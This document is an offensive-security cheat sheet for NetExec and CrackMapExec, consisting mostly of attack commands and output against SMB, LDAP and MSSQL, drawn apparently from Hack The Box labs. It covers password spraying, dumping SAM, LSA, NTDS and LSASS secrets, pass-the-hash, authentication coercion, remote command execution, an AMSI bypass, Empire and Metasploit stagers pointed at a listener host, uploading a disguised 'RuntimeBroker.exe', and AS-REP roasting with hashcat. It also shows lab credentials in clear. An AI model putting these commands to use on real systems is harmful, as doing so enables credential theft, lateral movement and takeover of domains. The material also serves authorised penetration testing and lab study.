# NetExec

## SMB

* attempt smb authentication to multiple hosts with one set of credentials&#x20;

```
./nxc smb targets.txt -u 'HTB.local\james' -p password123
```

* attempt smb auth to any host in a subnet with anonymous logon&#x20;

```
./nxc smb 172.16.1.0/24 -u anonymous -p ''
```

* smb authentication to a domain with a specific username and attempt a password wordlist

```
./nxc smb 172.16.1.13 -d DANTE.local -u 'gerald' -p /usr/share/seclists/Passwords/2020-200_most_used_passwords.txt
```

* attempt to authenticate with a known/potential password against a username list

```
./nxc smb 10.10.11.35 -d cicada.htb -u ~/Documents/htb/cicada/loot/users.txt -p 'Cicada$M6Corpb*@Lp#nZp!8'
SMB         10.10.11.35     445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:False)
SMB         10.10.11.35     445    CICADA-DC        [-] CICADA\Administrator:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB         10.10.11.35     445    CICADA-DC        [-] CICADA\Guest:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB         10.10.11.35     445    CICADA-DC        [-] CICADA\krbtgt:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB         10.10.11.35     445    CICADA-DC        [-] CICADA\CICADA-DC$:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB         10.10.11.35     445    CICADA-DC        [-] CICADA\john.smoulder:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB         10.10.11.35     445    CICADA-DC        [-] CICADA\sarah.dantelia:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB         10.10.11.35     445    CICADA-DC        [+] CICADA\michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8

```

### Discovery and authentication

* check one host, a subnet, or a file of targets for SMB details such as signing and domain

```bash
nxc smb TARGET
nxc smb 192.168.1.0/24
nxc smb targets.txt
```

* save hosts with SMB signing disabled for relay testing

```bash
nxc smb 192.168.1.0/24 --gen-relay-list relay.txt
```

* test anonymous access to the password policy, usernames, and shares; export usernames or brute force RIDs when allowed

```bash
nxc smb TARGET -u '' -p '' --pass-pol
nxc smb TARGET -u '' -p '' --users
nxc smb TARGET -u '' -p '' --users-export users.txt
nxc smb TARGET -u '' -p '' --rid-brute 9000 --log rid_brute.log
nxc smb TARGET -u '' -p '' --shares
```

* spray one password across users, test a password list, or pair user and password files line by line. `--continue-on-success` keeps testing after a valid login.

```bash
nxc smb TARGET -u users.txt -p 'PASSWORD' --continue-on-success
nxc smb TARGET -u USER -p passwords.txt
nxc smb TARGET -u users.txt -p passwords.txt --no-bruteforce --continue-on-success
```

* test local credentials instead of domain credentials

```bash
nxc smb TARGET -u Administrator -p 'PASSWORD' --local-auth
nxc smb TARGET -u USER -H 'NT_HASH' --local-auth --shares
```

### Sessions and host information

* list logged-on users and active sessions; filter logged-on users by name

```bash
nxc smb TARGET -u USER -p 'PASSWORD' --loggedon-users
nxc smb TARGET -u USER -p 'PASSWORD' --loggedon-users --loggedon-users-filter OTHER_USER
nxc smb TARGET -u USER -p 'PASSWORD' --sessions
```

* list computers, disks, local groups, domain groups, or members of a group

```bash
nxc smb TARGET -u USER -p 'PASSWORD' --computers
nxc smb TARGET -u USER -p 'PASSWORD' --disks
nxc smb TARGET -u USER -p 'PASSWORD' --local-groups
nxc smb TARGET -u USER -p 'PASSWORD' --groups
nxc smb TARGET -u USER -p 'PASSWORD' --groups Administrators
```

* run a WMI query, optionally in a different namespace

```bash
nxc smb TARGET -u USER -p 'PASSWORD' --wmi "SELECT Caption,ProcessId FROM Win32_Process WHERE Caption LIKE '%sysmon%'"
nxc smb TARGET -u USER -p 'PASSWORD' --wmi 'SELECT * FROM MSPower_DeviceEnable' --wmi-namespace 'root\WMI'
```

### Dumping secrets

* dump local SAM hashes, LSA secrets, or the NTDS database. Limit an NTDS dump to one user or enabled users when needed.

```bash
nxc smb TARGET -u USER -p 'PASSWORD' --sam
nxc smb TARGET -u USER -p 'PASSWORD' --lsa
nxc smb DC_FQDN -u USER -p 'PASSWORD' --ntds
nxc smb DC_FQDN -u USER -p 'PASSWORD' --ntds --user krbtgt
nxc smb DC_FQDN -u USER -p 'PASSWORD' --ntds --enabled
```

### Kerberos authentication

* authenticate with a password, AES key, or an existing Kerberos ticket cache

```bash
nxc smb DC_FQDN -u USER -p 'PASSWORD' --kerberos --shares
nxc smb DC_FQDN -u USER --aesKey AES_KEY --shares
nxc smb DC_FQDN -u USER -k --use-kcache --shares
```

* CME 5.4 can export command results or reuse a credential ID from its database

```bash
crackmapexec smb TARGET -u USER -p 'PASSWORD' --export results.txt
crackmapexec smb TARGET -id 4 -x whoami
```

### Modules

Module availability varies by NetExec version. Check `nxc smb -L` and `nxc smb -M MODULE --options` for the installed version.

```bash
nxc smb -L
nxc smb -M spider_plus --options
```

#### Delegate examples

* `gpp_privileges` - Reads privileges assigned through GPOs and resolves their SIDs.

```bash
nxc smb delegate.vl -u '' -p '' -t 1 -M gpp_privileges
```

* `gpp_autologin` - Searches SYSVOL `Registry.xml` files for autologon credentials.

```bash
nxc smb delegate.vl -u '' -p '' -t 1 -M gpp_autologin
```

* `gpp_password` - Searches SYSVOL Group Policy Preferences XML for stored passwords.

```bash
nxc smb delegate.vl -u '' -p '' -t 1 -M gpp_password
```

* `coerce_plus` - Uses PrinterBug to coerce the DC to authenticate to `rbcd-test.delegate.vl`.

```bash
netexec smb delegate.vl -u 'rbcd-test$' -p 'Megaman!1' -M coerce_plus -o LISTENER=rbcd-test.delegate.vl METHOD=PrinterBug
```

#### Share and authentication modules

* `spider_plus` crawls accessible shares and saves file listings. These options skip common administrative shares and include writable files.

```bash
nxc smb TARGET -u USER -p 'PASSWORD' -M spider_plus -o 'EXCLUDE_DIR=IPC$,print$,NETLOGON,SYSVOL' READ_ONLY=false
nxc smb TARGET -u USER -p 'PASSWORD' -M spider_plus -o 'EXCLUDE_DIR=IPC$,print$,NETLOGON,SYSVOL'
```

* `slinky` creates shortcut files in writable shares that reference an SMB listener. `CLEANUP=YES` removes them.

```bash
nxc smb TARGET -u USER -p 'PASSWORD' -M slinky -o SERVER=LISTENER_IP NAME=important
nxc smb TARGET -u USER -p 'PASSWORD' -M slinky -o NAME=important CLEANUP=YES
```

* `drop-sc` places a search connector in a writable share to trigger SMB authentication. Run the cleanup command afterward.

```bash
nxc smb TARGET -u USER -p 'PASSWORD' -M drop-sc -o URL='\\LISTENER_IP\secret' SHARE=SHARE FILENAME=secret
nxc smb TARGET -u USER -p 'PASSWORD' -M drop-sc -o CLEANUP=True FILENAME=secret
```

#### Host and credential modules

* `get_netconnections` lists network connections; `ioxidresolver` resolves network interfaces through DCOM.

```bash
nxc smb TARGET -u USER -p 'PASSWORD' -M get_netconnections
nxc smb TARGET -u USER -p 'PASSWORD' -M ioxidresolver
```

* `lsassy`, `procdump`, `handlekatz`, and `nanodump` extract credentials from LSASS using different dump methods.

```bash
nxc smb TARGET -u USER -p 'PASSWORD' -M lsassy
nxc smb TARGET -u USER -p 'PASSWORD' -M procdump
nxc smb TARGET -u USER -p 'PASSWORD' -M handlekatz
nxc smb TARGET -u USER -p 'PASSWORD' -M nanodump
```

* `keepass_discover` finds KeePass configuration files. `keepass_trigger` adds a database export trigger, polls for exported entries, or cleans up the trigger.

```bash
nxc smb TARGET -u USER -p 'PASSWORD' -M keepass_discover
nxc smb TARGET -u USER -p 'PASSWORD' -M keepass_trigger -o ACTION=ALL KEEPASS_CONFIG_PATH='C:/Users/USER/AppData/Roaming/KeePass/KeePass.config.xml'
nxc smb TARGET -u USER -p 'PASSWORD' -M keepass_trigger -o ACTION=CLEAN KEEPASS_CONFIG_PATH='C:/Users/USER/AppData/Roaming/KeePass/KeePass.config.xml'
nxc smb TARGET -u USER -p 'PASSWORD' -M keepass_trigger -o ACTION=ADD
nxc smb TARGET -u USER -p 'PASSWORD' -M keepass_trigger -o ACTION=RESTART
nxc smb TARGET -u USER -p 'PASSWORD' -M keepass_trigger -o ACTION=POLL
```

* `rdp` enables Remote Desktop when the account has the required access.

```bash
nxc smb TARGET -u USER -p 'PASSWORD' -M rdp -o ACTION=enable
```

#### Coercion and vulnerability modules

* `coerce_plus` tests available authentication coercion methods with a listener.

```bash
nxc smb TARGET -u USER -p 'PASSWORD' -M coerce_plus -o LISTENER=LISTENER_IP METHOD=ALL
nxc smb TARGET -u USER -p 'PASSWORD' -M coerce_plus -o LISTENER=LISTENER_IP METHOD=ShadowCoerce
```

* `zerologon`, `petitpotam`, `nopac`, `dfscoerce`, `shadowcoerce`, and `ms17-010` check the corresponding vulnerabilities or coercion paths.

```bash
nxc smb TARGET -u USER -p 'PASSWORD' -M zerologon
nxc smb TARGET -u USER -p 'PASSWORD' -M petitpotam
nxc smb TARGET -u USER -p 'PASSWORD' -M nopac
nxc smb TARGET -u USER -p 'PASSWORD' -M dfscoerce
nxc smb TARGET -u USER -p 'PASSWORD' -M shadowcoerce
nxc smb TARGET -u USER -p 'PASSWORD' -M ms17-010
```

#### Legacy CrackMapExec modules

These examples use CrackMapExec modules from an older release. Check that the module is installed before running them.

* `empire_exec` runs an Empire stager for the named listener; `web_delivery` runs a Metasploit web delivery stager.

```bash
crackmapexec smb TARGET -u USER -p 'PASSWORD' -M empire_exec -o LISTENER=http
crackmapexec smb TARGET -u USER -p 'PASSWORD' -M web_delivery -o URL=http://LISTENER_IP:8443/PATH
```

* `bh_owned` marks a host as owned in BloodHound. `createadmin` is a custom example module that creates a local administrator and requires that module to be installed.

```bash
crackmapexec smb TARGET -u USER -p 'PASSWORD' -M bh_owned -o PASS=BLOODHOUND_PASSWORD
crackmapexec smb TARGET -u USER -p 'PASSWORD' -M createadmin -o USER=NEW_USER PASS=NEW_PASSWORD
```

### Share Spidering

Search share contents for keywords (e.g. passwords in files):

```bash
nxc smb TARGET -d DOMAIN -u USER -p 'PASS' --spider SHARE_NAME --content --pattern "passw"

# Example:
nxc smb file01 -d NEXURA -u hwilliam -p 'dealer-screwed-gym1' --spider PRIVATE --content --pattern "passw"
SMB  //172.16.119.10/PRIVATE/hwilliam/Online passwords.xlsx [lastm:'2025-04-29 18:16' size:7360]
```

Search by file name, list everything with a regex, or search inside files:

```bash
nxc smb TARGET -u USER -p 'PASSWORD' --spider SHARE --pattern txt
nxc smb TARGET -u USER -p 'PASSWORD' --spider SHARE --regex .
nxc smb TARGET -u USER -p 'PASSWORD' --spider SHARE --content --regex Encrypt
```

### Download File from Share

```bash
nxc smb TARGET -d DOMAIN -u USER -p 'PASS' --share SHARE --get-file '\path\to\file.xlsx' /tmp/local_file.xlsx

# Example:
nxc smb file01 -d NEXURA -u hwilliam -p 'dealer-screwed-gym1' --share PRIVATE --get-file '\hwilliam\Online passwords.xlsx' /tmp/passwords.xlsx
```

### Upload File to Share

```bash
./nxc smb 172.16.1.13 -u Administrator -H aad3b435b51404eeaad3b435b51404ee:d0629f5539666892bf9ba9b34daa125c --put-file /opt/wmiexec2/RuntimeBroker.exe \\xampp\\apache\\bin\\iconv\\RuntimeBroker.exe
```

### Read Remote Files via Command Execution

Use `-X` (PowerShell) to read files on the remote target:

```bash
nxc smb TARGET -u USER -H "NTHASH" --share C$ -X "type C:\path\to\file.txt"
```

### Pass the Hash with NT Hash Only

When you only have the NT hash (no LM hash), prefix with a colon:

```bash
nxc smb TARGET -u Administrator -H ':30B3783CE2ABF1AF70F77D0660CF3453' --shares
```

### Threading Through Tunnels

When running nxc through sliver tunnels or port forwards, limit threads to avoid killing the tunnel:

```bash
nxc smb 127.0.0.1 -u david -d DOMAIN -H HASH --shares --port 4445 -t 1
```

---

### Execution of Commands

* execute cmd.exe command

```
./nxc smb 10.10.11.35 -d cicada.htb -u 'CICADA\emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt' -x whoami
```

* execute powershell command&#x20;

```
./nxc smb 10.10.11.35 -d cicada.htb -u 'CICADA\emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt' -X whoami
```

### mmcexec Execution

* cmd.exe and powershell.exe

```
./nxc smb 10.10.11.35 -d cicada.htb -u 'CICADA\emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt' --exec-method mmcexec -x whoami
./nxc smb 10.10.11.35 -d cicada.htb -u 'CICADA\emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt' --exec-method mmcexec -X whoami
```

### atexec Scheduled task execution

* cmd.exe and powershell.exe

```
./nxc smb 10.10.11.35 -d cicada.htb -u 'CICADA\emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt' --exec-method atexec -x dir
./nxc smb 10.10.11.35 -d cicada.htb -u 'CICADA\emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt' --exec-method atexec -X dir
```

### smbexec command execution

* cmd.exe and powershell.exe

```
./nxc smb 10.10.11.35 -d cicada.htb -u 'CICADA\emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt' --exec-method smbexec -x dir
./nxc smb 10.10.11.35 -d cicada.htb -u 'CICADA\emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt' --exec-method smbexec -X dir
```

### wmiexec command execution

* cmd.exe and powershell.exe

```
./nxc smb 10.10.11.35 -d cicada.htb -u 'CICADA\emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt' --exec-method wmiexec -x dir
./nxc smb 10.10.11.35 -d cicada.htb -u 'CICADA\emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt' --exec-method wmiexec -X dir
```

### PowerShell with an AMSI bypass script

Use `-X` for PowerShell execution and supply a local bypass script when needed:

```bash
nxc smb TARGET -u USER -p 'PASSWORD' -X '$PSVersionTable' --amsi-bypass amsibypass.txt
```

### PowerHuntShares — Automated Share Hunting

For large-scale share discovery and hunting, use PowerHuntShares:

```powershell
Import-Module .\PowerHuntShares.psm1
Invoke-HuntSMBShares -Threads 100 -OutputDirectory c:\Users\Public
```

### Additional command combinations

* export the anonymous password policy or user list with CME 5.4

```bash
crackmapexec smb TARGET -u '' -p '' --pass-pol --export passpol.txt
crackmapexec smb TARGET -u '' -p '' --users --export users.txt
```

* upload to a named share, or download and upload through a local account

```bash
nxc smb TARGET -u USER -p 'PASSWORD' --share SHARE --put-file local.txt remote.txt
nxc smb TARGET -u Administrator -p 'PASSWORD' --local-auth --share C$ --get-file remote.txt local.txt
nxc smb TARGET -u Administrator -p 'PASSWORD' --local-auth --put-file local.txt remote.txt
```

* run CMD or PowerShell with local credentials; a remote Chisel server can expose a SOCKS listener

```bash
nxc smb TARGET -u Administrator -p 'PASSWORD' --local-auth -x whoami
nxc smb TARGET -u Administrator -H NT_HASH --local-auth -X '$PSVersionTable'
nxc smb TARGET -u USER -p 'PASSWORD' -x 'C:\Windows\Temp\chisel.exe server --socks5'
```

* check module options and target a single share with `spider_plus`

```bash
nxc smb -M slinky --options
nxc smb -M drop-sc --options
nxc smb -M coerce_plus --options
nxc smb -M rdp --options
crackmapexec smb -M web_delivery --options
crackmapexec smb -M bh_owned --options
nxc smb TARGET -u USER -p 'PASSWORD' -M spider_plus --share SHARE
```

* use a cached Kerberos ticket for replication or SMB module checks

```bash
nxc smb DC_FQDN -u USER -k --use-kcache --ntds
nxc smb DC_FQDN -u USER -k --use-kcache -M coerce_plus -o LISTENER=LISTENER_IP -o METHOD=ALL
nxc smb DC_FQDN -u USER -k --use-kcache -M nopac
nxc smb DC_FQDN -u USER -k --use-kcache -M zerologon
```

## LDAP

* attempt authentication to ldap with a username list and a valid password

```
./nxc ldap 10.10.11.35 -d cicada.htb -u ~/Documents/htb/cicada/loot/users.txt -p 'Cicada$M6Corpb*@Lp#nZp!8'
```

* list of users and computers with flag TRUSTED\_FOR\_DELEGATION

```
./nxc ldap 10.10.11.35 -d cicada.htb -u 'CICADA\michael.wrightson' -p 'Cicada$M6Corpb*@Lp#nZp!8' --trusted-for-delegation
SMB         10.10.11.35     445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:False)
LDAP        10.10.11.35     389    CICADA-DC        [+] CICADA\michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8
LDAP        10.10.11.35     389    CICADA-DC        CICADA-DC$
```

* get admin count and their usernames&#x20;

```
./nxc ldap 10.10.11.35 -d cicada.htb -u 'CICADA\michael.wrightson' -p 'Cicada$M6Corpb*@Lp#nZp!8' --admin-count
SMB         10.10.11.35     445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:False)
LDAP        10.10.11.35     389    CICADA-DC        [+] CICADA\michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8
LDAP        10.10.11.35     389    CICADA-DC        Administrator
LDAP        10.10.11.35     389    CICADA-DC        Administrators
LDAP        10.10.11.35     389    CICADA-DC        Print Operators
LDAP        10.10.11.35     389    CICADA-DC        Backup Operators
LDAP        10.10.11.35     389    CICADA-DC        Replicator
LDAP        10.10.11.35     389    CICADA-DC        krbtgt
LDAP        10.10.11.35     389    CICADA-DC        Domain Controllers
LDAP        10.10.11.35     389    CICADA-DC        Schema Admins
LDAP        10.10.11.35     389    CICADA-DC        Enterprise Admins
LDAP        10.10.11.35     389    CICADA-DC        Domain Admins
LDAP        10.10.11.35     389    CICADA-DC        Server Operators
LDAP        10.10.11.35     389    CICADA-DC        Account Operators
LDAP        10.10.11.35     389    CICADA-DC        Read-only Domain Controllers
LDAP        10.10.11.35     389    CICADA-DC        Key Admins
LDAP        10.10.11.35     389    CICADA-DC        Enterprise Key Admins
LDAP        10.10.11.35     389    CICADA-DC        Dev Support
LDAP        10.10.11.35     389    CICADA-DC        emily.oscars
```

* get users on the box, passwords can be in the comment field&#x20;

```
./nxc ldap 10.10.11.35 -d cicada.htb -u 'CICADA\michael.wrightson' -p 'Cicada$M6Corpb*@Lp#nZp!8' --users
SMB         10.10.11.35     445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:False)
LDAP        10.10.11.35     389    CICADA-DC        [+] CICADA\michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8
LDAP        10.10.11.35     389    CICADA-DC        [*] Enumerated 8 domain users: CICADA
LDAP        10.10.11.35     389    CICADA-DC        -Username-                    -Last PW Set-       -BadPW- -Description-
LDAP        10.10.11.35     389    CICADA-DC        Administrator                 2024-08-26 20:08:03 2       Built-in account for administering the computer/domain
LDAP        10.10.11.35     389    CICADA-DC        Guest                         2024-08-28 17:26:56 2       Built-in account for guest access to the computer/domain
LDAP        10.10.11.35     389    CICADA-DC        krbtgt                        2024-03-14 11:14:10 3       Key Distribution Center Service Account
LDAP        10.10.11.35     389    CICADA-DC        john.smoulder                 2024-03-14 12:17:29 2
LDAP        10.10.11.35     389    CICADA-DC        sarah.dantelia                2024-03-14 12:17:29 2
LDAP        10.10.11.35     389    CICADA-DC        michael.wrightson             2024-03-14 12:17:29 0
LDAP        10.10.11.35     389    CICADA-DC        david.orelious                2024-03-14 12:17:29 0       Just in case I forget my password is aRt$Lp#7t*VQ!3
LDAP        10.10.11.35     389    CICADA-DC        emily.oscars                  2024-08-22 21:20:17 0

```

* get groups on the machine via ldap&#x20;

```
./nxc ldap 10.10.11.35 -d cicada.htb -u 'CICADA\michael.wrightson' -p 'Cicada$M6Corpb*@Lp#nZp!8' --groups
SMB         10.10.11.35     445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:False)
LDAP        10.10.11.35     389    CICADA-DC        [+] CICADA\michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8
LDAP        10.10.11.35     389    CICADA-DC        Administrators
LDAP        10.10.11.35     389    CICADA-DC        Users
LDAP        10.10.11.35     389    CICADA-DC        Guests
LDAP        10.10.11.35     389    CICADA-DC        Print Operators
LDAP        10.10.11.35     389    CICADA-DC        Backup Operators
LDAP        10.10.11.35     389    CICADA-DC        Replicator
LDAP        10.10.11.35     389    CICADA-DC        Remote Desktop Users
LDAP        10.10.11.35     389    CICADA-DC        Network Configuration Operators
LDAP        10.10.11.35     389    CICADA-DC        Performance Monitor Users
LDAP        10.10.11.35     389    CICADA-DC        Performance Log Users
LDAP        10.10.11.35     389    CICADA-DC        Distributed COM Users
LDAP        10.10.11.35     389    CICADA-DC        IIS_IUSRS
LDAP        10.10.11.35     389    CICADA-DC        Cryptographic Operators
LDAP        10.10.11.35     389    CICADA-DC        Event Log Readers
LDAP        10.10.11.35     389    CICADA-DC        Certificate Service DCOM Access
LDAP        10.10.11.35     389    CICADA-DC        RDS Remote Access Servers
LDAP        10.10.11.35     389    CICADA-DC        RDS Endpoint Servers
LDAP        10.10.11.35     389    CICADA-DC        RDS Management Servers
LDAP        10.10.11.35     389    CICADA-DC        Hyper-V Administrators
LDAP        10.10.11.35     389    CICADA-DC        Access Control Assistance Operators
LDAP        10.10.11.35     389    CICADA-DC        Remote Management Users
--snip--
```

* enumerate domain controllers

```
./nxc ldap 10.10.11.35 -d cicada.htb -u 'CICADA\michael.wrightson' -p 'Cicada$M6Corpb*@Lp#nZp!8' --dc-list
```

* get active users (non expired) via ldap&#x20;

```
./nxc ldap 10.10.11.35 -d cicada.htb -u 'CICADA\michael.wrightson' -p 'Cicada$M6Corpb*@Lp#nZp!8' --active-users
SMB         10.10.11.35     445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:False)
LDAP        10.10.11.35     389    CICADA-DC        [+] CICADA\michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8
LDAP        10.10.11.35     389    CICADA-DC        [*] Total records returned: 7, total 1 user(s) disabled
LDAP        10.10.11.35     389    CICADA-DC        -Username-                    -Last PW Set-       -BadPW- -Description-
LDAP        10.10.11.35     389    CICADA-DC        Administrator                 2024-08-26 20:08:03 2       Built-in account for administering the computer/domain
LDAP        10.10.11.35     389    CICADA-DC        Guest                         2024-08-28 17:26:56 2       Built-in account for guest access to the computer/domain
LDAP        10.10.11.35     389    CICADA-DC        john.smoulder                 2024-03-14 12:17:29 2
LDAP        10.10.11.35     389    CICADA-DC        sarah.dantelia                2024-03-14 12:17:29 2
LDAP        10.10.11.35     389    CICADA-DC        michael.wrightson             2024-03-14 12:17:29 0
LDAP        10.10.11.35     389    CICADA-DC        david.orelious                2024-03-14 12:17:29 0       Just in case I forget my password is aRt$Lp#7t*VQ!3
LDAP        10.10.11.35     389    CICADA-DC        emily.oscars                  2024-08-22 21:20:17 0

```

* get bloodhound scan via ldap remote with net-exec

```
./nxc ldap 10.10.11.35 -d cicada.htb --dns-server 10.10.11.35 -u 'CICADA\michael.wrightson' -p 'Cicada$M6Corpb*@Lp#nZp!8' --bloodhound
```

### Enumeration and roasting

* list users, groups, computers, accounts with PASSWD_NOTREQD, and the domain SID

```bash
nxc ldap DC_FQDN -u USER -p 'PASSWORD' --users --groups
nxc ldap DC_FQDN -u USER -p 'PASSWORD' --computers
nxc ldap DC_FQDN -u USER -p 'PASSWORD' --password-not-required
nxc ldap DC_FQDN -u USER -p 'PASSWORD' --get-sid
```

* request Kerberoast hashes for accounts with service principal names

```bash
nxc ldap DC_FQDN -u USER -p 'PASSWORD' --kerberoasting kerberoast.txt
```

* pair username and password files during a spray, or keep testing after a valid login

```bash
nxc ldap DC_FQDN -u users.txt -p passwords.txt --no-bruteforce --continue-on-success
nxc ldap DC_FQDN -u users.txt -p 'PASSWORD' --continue-on-success
```

* query LDAP with an existing Kerberos ticket cache

```bash
nxc ldap DC_FQDN -u USER -k --use-kcache --users
```

### Modules

```bash
nxc ldap --help
nxc ldap -L
nxc ldap -M user-desc --options
```

* `user-desc` searches user descriptions for selected keywords. Use `-o KEYWORDS` to change the search terms.

```bash
nxc ldap DC_FQDN -u USER -p 'PASSWORD' -M user-desc
nxc ldap DC_FQDN -u USER -p 'PASSWORD' -M user-desc -o KEYWORDS=pwd,admin
```

* `groupmembership` lists the named user's group memberships.

```bash
nxc ldap DC_FQDN -u USER -p 'PASSWORD' -M groupmembership -o USER=OTHER_USER
```

* `get-network` retrieves DNS records and addresses. `ALL=true` includes all available records.

```bash
nxc ldap DC_FQDN -u USER -p 'PASSWORD' -M get-network -o ALL=true
```

* `laps` retrieves readable LAPS passwords, and `maq` reads MachineAccountQuota.

```bash
nxc ldap DC_FQDN -u USER -p 'PASSWORD' -M laps
nxc ldap DC_FQDN -u USER -p 'PASSWORD' -M maq
```

* `daclread` inspects access entries on a directory object. This example filters for DCSync rights.

```bash
nxc ldap DC_FQDN -u USER -p 'PASSWORD' -M daclread -o TARGET_DN='DC=example,DC=local' ACTION=read RIGHTS=DCSync
nxc ldap DC_FQDN -u USER -p 'PASSWORD' -M daclread -o TARGET=OTHER_USER ACTION=read
```

* `adcs` discovers certificate enrollment services, and `pre2k` checks pre-created computer accounts.

```bash
nxc ldap DC_FQDN -u USER -p 'PASSWORD' -M adcs
nxc ldap DC_FQDN -u USER -p 'PASSWORD' -M pre2k
```

### AS-REP roasting with known usernames

When you have candidate domain usernames, `--asreproast` can request AS-REP material without a password for accounts that do not require Kerberos pre-authentication. The observed command supplied two usernames, an empty password, and an output file:

```bash
nxc ldap DC_FQDN -u USER1 USER2 -p '' --asreproast asrep.txt
```

The useful result was a Hashcat-ready AS-REP line for one of those users:

```text
LDAP  DC_IP  389  DC  $krb5asrep$23$USER1@DOMAIN:CHECKSUM$ENCRYPTED_DATA
```

The observed hash was cracked with Hashcat mode `18200`:

```bash
hashcat -a0 -m 18200 'FULL_ASREP_HASH' /opt/rockyou.txt
```

### Enumeration command generator

This helper prints NetExec LDAP enumeration commands for a target and account; it does not run them. Save it as `nxc_ldap_enum.py` and run `python3 nxc_ldap_enum.py DC_FQDN USER PASSWORD_OR_HASH`. A 32-character third argument selects `-H` for an NT hash, the literal `k` selects `-k --use-kcache`, and any other value selects `-p` for a password. The hash selection is based only on length. The generated commands use one thread (`-t 1`).

```python
#!/usr/bin/python3
import sys

def gen_cmd(target: str, username: str, password: str) -> None:
    print(f"TARGET={target}")
    print(f"USER={username}")
    print(f"PASS='{password}'")

    modules = ["get-desc-users", "get-info-users", f"groupmembership -o user='{username}'", "maq", "daclread", "badsuccessor", "adcs", "laps", "pre2k", "get-network"]
    non_modules = ["--gmsa", "--find-delegation"]

    password_command_base = f"nxc ldap $TARGET -u $USER -p $PASS -t 1 "
    hash_command_base = f"nxc ldap $TARGET -u $USER -H $PASS -t 1 "
    kerberos_base = f"nxc ldap $TARGET -u $USER -t 1 -k --use-kcache "
    if len(password) == 32:
        for module in modules:
            print(hash_command_base + "-M " + module)
        for non_mod in non_modules:
            print(hash_command_base + non_mod)
    elif password == "k":
        for module in modules:
            print(kerberos_base + "-M " + module)
        for non_mod in non_modules:
            print(kerberos_base + non_mod)
    else:
        for module in modules:
            print(password_command_base + "-M " + module)
        for non_mod in non_modules:
            print(password_command_base + non_mod)

def main():
    if len(sys.argv) <= 3:
        print(f"{sys.argv[0]} <target> <username> <password || hash>")
        return
    gen_cmd(sys.argv[1], sys.argv[2], sys.argv[3])

main()
```

`-M` invokes a module; `-o` supplies a module option. The two long flags are built-in LDAP options rather than modules.

| Module or option | Purpose |
| --- | --- |
| `get-desc-users` | List user account `description` fields. |
| `get-info-users` | List user account `info` fields, which may contain operational notes or credentials. |
| `groupmembership -o user='USER'` | Show the specified user's group memberships. |
| `maq` | Read the domain's MachineAccountQuota value. |
| `daclread` | Read access control entries on Active Directory objects. |
| `badsuccessor` | Check DC support and OU permissions relevant to dMSA BadSuccessor abuse. |
| `adcs` | Find AD CS enrollment services and certificate template names. |
| `laps` | Retrieve LAPS passwords readable by the authenticated account. |
| `pre2k` | Find pre-created computer accounts and attempt to obtain their TGTs. |
| `get-network` | Query Active Directory DNS records and associated IP addresses. |
| `--gmsa` | Enumerate gMSA accounts, permitted password readers, and password-derived keys when readable. |
| `--find-delegation` | List accounts configured for unconstrained, constrained, or resource-based constrained delegation. |

See the [NetExec LDAP implementation](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/protocols/ldap.py) for `--gmsa` and the [NetExec delegation guide](https://www.netexec.wiki/ldap-protocol/find-misconfigured-delegation) for `--find-delegation`.

### Additional LDAP combinations

* inspect module options before running them

```bash
nxc ldap -M maq --options
nxc ldap -M get-network --options
nxc ldap -M laps --options
nxc ldap -M daclread --options
```

* pair a username and password file while requesting AS-REP hashes

```bash
nxc ldap DC_FQDN -u users.txt -p passwords.txt --no-bruteforce --asreproast asrep.txt
```

* use a Kerberos ticket cache for LDAP module queries

```bash
nxc ldap DC_FQDN -u USER -k --use-kcache -M groupmembership -o USER=OTHER_USER
nxc ldap DC_FQDN -u USER -k --use-kcache -M daclread -o TARGET_DN='DC=example,DC=local' ACTION=read RIGHTS=DCSync
```

## MSSQL

* MSSQL Enumeration with netexec
* Permissions enumeration

```
nxc mssql $ip -u external_user -p 'password123' -M mssql_priv
nxc mssql $ip -u external_user -p 'password123' -M mssql_priv --local-auth
```

* Attempt to enumerate user impersonation

```
nxc mssql $ip -u external_user -p 'password123' -M enum_impersonate --local-auth
```

* enumerate users with active login sessions

```
nxc mssql $ip -u external_user -p 'password123' -M enum_logins --local-auth
```

* attempt to priv esc with mssql

```
nxc mssql $ip -u external_user -p 'password123' -M mssql_priv -o Action=privesc  --local-auth
```

* Access MSSQL and run a command with a password&#x20;

```
./nxc mssql 172.16.1.5 -u sophie -p thisisagoodpassword -X whoami --local-auth
MSSQL       172.16.1.5      1433   DANTE-SQL01      [*] Windows 10.0 Build 14393 (name:DANTE-SQL01) (domain:DANTE-SQL01)
